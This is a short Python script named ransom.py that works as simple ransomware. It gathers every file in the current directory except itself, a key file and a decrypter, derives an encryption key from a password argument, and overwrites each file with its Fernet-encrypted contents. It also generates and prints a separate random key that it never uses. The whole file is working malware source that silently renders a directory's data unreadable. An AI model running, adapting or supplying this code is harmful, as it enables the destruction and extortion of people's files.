import os, sys, base64, hashlib
from cryptography.fernet import Fernet

files = []

for file in os.listdir():
	if file == "ransom.py" or file == "generatedkey.key" or file == "ransomdecrypter.py":
		continue #do not encrypt the current file we are working with or the key
	if os.path.isfile(file):
		files.append(file) #do not add if this is a directory, only if a file

print(files)

key = Fernet.generate_key()

print(key)

if len(sys.argv) != 2:
    print("[-] Usage: python ransom.py <your_password>")
    sys.exit(1)

password = sys.argv[1]
key = base64.urlsafe_b64encode(hashlib.sha256(password.encode()).digest())

for file in files:
	with open(file,"rb") as the_file:
		contents = the_file.read()
	contents_encrypted = Fernet(key).encrypt(contents)
	with open(file,"wb") as the_file:
		the_file.write(contents_encrypted)